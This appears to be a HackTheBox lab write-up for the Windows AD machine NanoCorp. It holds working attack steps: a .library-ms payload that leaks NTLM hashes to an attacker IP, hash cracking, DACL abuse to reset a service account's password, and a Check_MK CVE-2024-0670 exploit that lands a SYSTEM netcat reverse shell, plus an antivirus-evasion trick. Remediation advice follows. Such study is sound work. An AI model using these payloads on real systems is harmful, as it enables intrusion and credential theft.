---
id: "HTB-2026-NANOCORP"
title: "HTB NanoCorp Writeup: NTLM Leak to SYSTEM (Hard Windows)"
seoTitle: "HTB NanoCorp Writeup: NTLM Leak to SYSTEM"
seoDescription: "HTB NanoCorp (nanocorp.htb) writeup, Hard Windows AD: NTLM hash coercion (CVE-2025-24071), DACL abuse to WinRM, then Check_MK CVE-2024-0670 to SYSTEM."
excerpt: "HTB NanoCorp (nanocorp.htb) writeup, Hard Windows AD: NTLM hash coercion (CVE-2025-24071), DACL abuse to WinRM, then Check_MK CVE-2024-0670 to SYSTEM."
date: "2025-11-08"
updated: "2026-12-08"
retired: "2026-06-20"
tags: ["WRITEUP", "HACKTHEBOX", "WINDOWS", "HARD", "ACTIVE-DIRECTORY", "CVE-2025-24071", "CVE-2024-0670", "DACL", "NTLM-COERCION"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "WINDOWS"
difficulty: "HARD"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Route through the machine

NanoCorp is a Hard Windows AD box whose chain, as recorded in the lab notes, is **coerce an NTLM authentication out of a careers web app (CVE-2025-24071) to capture `web_svc` → crack it → walk a DACL path (`web_svc` → IT_SUPPORT → `monitoring_svc`) → WinRM as `monitoring_svc` (user flag) → abuse the Check_MK agent's SYSTEM-context command loop (CVE-2024-0670) to get a SYSTEM shell**. It is a clean study in two themes: forcing a host to authenticate to you, and turning a chain of Active Directory rights into access.

`nanocorp.htb` is the domain, `dc01.nanocorp.htb` the DC, and `hire.nanocorp.htb` a web vhost on the same host. `<LAB_IP>` is the per-session address and `<ATTACKER_IP>` your VPN IP; passwords, hashes and flags are redacted. The DC clock runs ~7 hours ahead, so Kerberos steps run under `faketime`.

## Coerce an NTLM authentication from the web app

The site at `hire.nanocorp.htb` lets applicants upload a resume as a `.zip`.

### Why a `.library-ms` inside a zip leaks a hash

CVE-2025-24071 is an NTLM-leak via Windows Library files. A `.library-ms` file is XML that can declare a `simpleLocation` URL. When Windows Explorer (or an indexing/preview process) handles such a file — including one extracted from an uploaded archive on the server — it resolves that location. Point it at a UNC path (`\\<ATTACKER_IP>\share`) and the host connects over SMB and authenticates automatically, sending the service account's NetNTLMv2. No code runs; the mere act of processing the file leaks a hash.

```xml
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <searchConnectorDescriptionList><searchConnectorDescription>
    <simpleLocation><url>\\<ATTACKER_IP>\share</url></simpleLocation>
  </searchConnectorDescription></searchConnectorDescriptionList>
</libraryDescription>
```

Zip the payload, start Responder to catch the SMB authentication, and submit it through the upload form:

```bash
(cd loot && zip exploit.zip payload.library-ms)
# Responder -I tun0 running in another terminal
curl -s -X POST http://hire.nanocorp.htb/upload.php \
  -F "fullname=Test" -F "email=t@t.com" -F "position=Software Engineer" \
  -F "resume=@loot/exploit.zip;type=application/zip"
```

Responder logs a NetNTLMv2 for `web_svc`. A NetNTLMv2 is a salted challenge-response, so it cannot be replayed directly — but it is crackable offline:

```bash
hashcat -m 5600 loot/hash.txt /usr/share/wordlists/rockyou.txt
```

That recovers `web_svc`'s password.

## Walk the DACL path to `monitoring_svc`

BloodHound shows a clean escalation chain of object rights:

```text
web_svc --[AddSelf]--> IT_SUPPORT --[ForceChangePassword]--> monitoring_svc --[MemberOf]--> Remote Management Users
```

### Why each edge is usable

`AddSelf` on a group means you may add *yourself* as a member — so `web_svc` can join `IT_SUPPORT`. `IT_SUPPORT` holds `ForceChangePassword` over `monitoring_svc`, which lets you set that account's password without knowing the old one. And `monitoring_svc` is in Remote Management Users, which grants WinRM. One important wrinkle: `monitoring_svc` is in **Protected Users**, so NTLM is refused for it and you must authenticate with Kerberos.

```bash
bloodyAD --host <LAB_IP> -d nanocorp.htb -u web_svc -p '<PASSWORD>' add groupMember IT_SUPPORT web_svc
bloodyAD --host <LAB_IP> -d nanocorp.htb -u web_svc -p '<PASSWORD>' set password monitoring_svc '<NEW_PASSWORD>'
getTGT.py 'nanocorp.htb/monitoring_svc:<NEW_PASSWORD>' -dc-ip <LAB_IP>
evil-winrm -i dc01.nanocorp.htb -u monitoring_svc -p '<NEW_PASSWORD>' -r NANOCORP.HTB -S
```

Because the DC clock is skewed and Protected Users forces Kerberos, run these inside a `faketime` shell aligned to the DC time; impacket's pure-Python `getTGT.py` tolerates the offset where GSSAPI-based tools may not. The WinRM session reads `user.txt`.

## Root: abuse the Check_MK agent (CVE-2024-0670)

### Why a monitoring agent is a privilege escalation

The host runs the Check_MK monitoring agent, whose controller runs as `NT AUTHORITY\SYSTEM`. A legacy mechanism in the affected versions has it periodically scan `C:\Windows\Temp` and execute files matching `cmk_all_*.cmd` — and `C:\Windows\Temp` is writable by authenticated users. Any `.cmd` you plant there therefore runs as SYSTEM the next time the agent cycles. That is CVE-2024-0670.

Three practical obstacles appear, each with a simple fix:

- **Old trap files are locked.** Earlier `cmk_all_*.cmd` files may exist and be owned/locked by SYSTEM, so you cannot overwrite them. Use a fresh, guaranteed-empty filename range (e.g. `cmk_all_8000_0.cmd` through `cmk_all_10000_0.cmd`).
- **AV flags the obvious payload.** A plain `nc.exe -e cmd.exe` is signatured. Splitting the `-e` flag across environment variables in the batch script (`set "a=-" & set "b=e" & nc.exe %a%%b% ...`) evades the simple signature.
- **WinRM message-size limits.** Writing thousands of trap files in one request exceeds the protocol limit, so create them in chunks (about 100 per batch).

Deploy the traps, upload `nc.exe`, and trigger the agent — repairing its MSI (`msiexec /fa {GUID} /qn`) forces an immediate cycle instead of waiting:

```powershell
# from the monitoring_svc WinRM session, after staging nc.exe and the cmk_all_*.cmd traps
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'msiexec.exe /fa {GUID} /qn'
```

The agent executes a planted `.cmd` as SYSTEM and the reverse shell lands with full privileges, giving `root.txt`.

## Remediation and checks

- Patch the Windows Library-file NTLM leak (CVE-2025-24071) and, more broadly, treat any feature that processes attacker-supplied files on a server as a coercion risk: block outbound SMB/WebDAV from servers and disable automatic preview/indexing of uploads.
- Audit and break DACL chains: `AddSelf` to a sensitive group plus `ForceChangePassword` to a WinRM-capable account is a full lateral-movement path. Remove unnecessary write edges and monitor group-membership and password-reset events.
- Protected Users helps against NTLM replay but did not stop this chain, because the reset gave a password; enforce strong, rotated service-account passwords so the captured NetNTLMv2 cannot be cracked.
- Patch Check_MK to a fixed version (CVE-2024-0670) and ensure monitoring agents do not execute files from world-writable directories. Restrict write access to `C:\Windows\Temp`.

## References

- Lab notes: `rstride/htb` `box/windows/hard/nanocorp/writeup.md`
- [0xdf — HTB: NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html) (retirement date 20 Jun 2026)
- [NVD — CVE-2025-24071 (Windows Library NTLM leak)](https://nvd.nist.gov/vuln/detail/CVE-2025-24071)
- [NVD — CVE-2024-0670 (Checkmk agent privilege escalation)](https://nvd.nist.gov/vuln/detail/CVE-2024-0670)
